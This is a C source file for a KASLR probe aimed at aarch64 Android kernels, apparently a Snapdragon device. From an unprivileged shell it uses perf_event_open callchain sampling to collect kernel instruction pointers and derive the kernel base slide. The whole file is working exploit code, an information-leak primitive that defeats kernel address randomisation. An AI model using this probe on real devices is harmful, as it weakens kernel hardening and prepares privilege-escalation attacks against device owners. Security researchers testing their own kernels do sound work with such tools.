// Minimal unprivileged KASLR probe via perf_event_open(2) callchain sampling.
// Logic follows the 4.14.190-perf+ Snapdragon port's perf_leak_sd720g.c idea:
// if the kernel hands uid 2000 sample records containing kernel IPs, the
// minimum observed IP is (near) _text and the slide falls out.
//
// Build: aarch64-linux-gnu-gcc -O2 -static -fno-pie -no-pie -Wall
//          -o perfleak perfleak.c   (see build.sh; no -pthread)
#define _GNU_SOURCE
#include <errno.h>
#include <linux/perf_event.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <unistd.h>

static int perf_open(struct perf_event_attr *a, pid_t pid, int cpu, int grp,
                     unsigned long flags)
{
    return (int)syscall(__NR_perf_event_open, a, pid, cpu, grp, flags);
}

#define NPG 8                       /* ring: 1 meta page + 8 data pages */
static uint8_t *ring;

#define MAXK 8192
static unsigned long kips[MAXK];
static int nk;

static void add_ip(unsigned long ip)
{
    if (ip >= 0xffffff8000000000UL && nk < MAXK)
        kips[nk++] = ip;
}

/* copy len bytes out of the ring at logical offset off, wrapping as needed */
static void ring_copy(void *dst, uint8_t *base, size_t dsz, size_t off, size_t len)
{
    size_t first = dsz - off;
    if (first > len) first = len;
    memcpy(dst, base + off, first);
    if (len > first)
        memcpy((uint8_t *)dst + first, base, len - first);
}

int main(void)
{
    struct perf_event_attr a;
    memset(&a, 0, sizeof a);
    a.type = PERF_TYPE_SOFTWARE;
    a.size = sizeof a;
    a.config = PERF_COUNT_SW_CPU_CLOCK;
    a.sample_period = 1;
    a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_CALLCHAIN;
    a.exclude_user = 1;
    a.exclude_hv = 1;
    a.wakeup_events = 1;

    int fd = perf_open(&a, 0, -1, -1, 0);
    if (fd < 0) {
        printf("perf_event_open failed: errno=%d (%s)\n", errno, strerror(errno));
        return 1;
    }
    printf("perf_event_open OK fd=%d\n", fd);

    size_t len = (1 + NPG) * (size_t)getpagesize();
    ring = mmap(NULL, len, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (ring == MAP_FAILED) {
        printf("mmap failed: errno=%d (%s)\n", errno, strerror(errno));
        return 1;
    }
    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);

    /* Generate kernel activity: syscalls with the event on this task. */
    int nsamp = 0;
    for (int round = 0; round < 200 && nk < MAXK; round++) {
        for (int i = 0; i < 2000; i++)
            (void)getppid();

        struct perf_event_mmap_page *meta = (void *)ring;
        __sync_synchronize();
        uint64_t head = meta->data_head, tail = meta->data_tail;
        uint8_t *base = ring + getpagesize();
        size_t dsz = (size_t)NPG * getpagesize();
        while (tail < head) {
            struct perf_event_header h;
            ring_copy(&h, base, dsz, tail % dsz, sizeof h);
            if (h.size < sizeof h || h.size > 4096)
                break;
            if (h.type == PERF_RECORD_SAMPLE) {
                uint8_t rec[4096];
                ring_copy(rec, base, dsz, tail % dsz, h.size);
                size_t p = sizeof h;
                uint64_t ip, nr;
                memcpy(&ip, rec + p, 8); p += 8;
                memcpy(&nr, rec + p, 8); p += 8;
                add_ip(ip);
                if (getenv("CHAINS")) {
                    printf("CHAIN pc=0x%lx nr=%lu:", (unsigned long)ip, (unsigned long)nr);
                    for (uint64_t k = 0; k < nr && k < 32; k++) {
                        uint64_t e;
                        if (p + 8 > h.size) break;
                        memcpy(&e, rec + p, 8); p += 8;
                        printf(" %lx", (unsigned long)e);
                        add_ip(e);
                    }
                    printf("\n");
                } else {
                    for (uint64_t k = 0; k < nr && k < 32; k++) {
                        uint64_t e;
                        if (p + 8 > h.size) break;
                        memcpy(&e, rec + p, 8); p += 8;
                        add_ip(e);
                    }
                }
                nsamp++;
            }
            tail += h.size;
        }
        meta->data_tail = tail;
    }
    /* unique + sort */
    for (int i = 0; i < nk; i++)
        for (int j = i + 1; j < nk; j++)
            if (kips[j] < kips[i]) { unsigned long t = kips[i]; kips[i] = kips[j]; kips[j] = t; }
    int u = 0;
    for (int i = 0; i < nk; i++)
        if (i == 0 || kips[i] != kips[i - 1]) kips[u++] = kips[i];
    printf("samples=%d kernel_ips=%d unique=%d\n", nsamp, nk, u);
    for (int i = 0; i < u; i++)
        printf("IP 0x%lx\n", kips[i]);
    return 0;
}
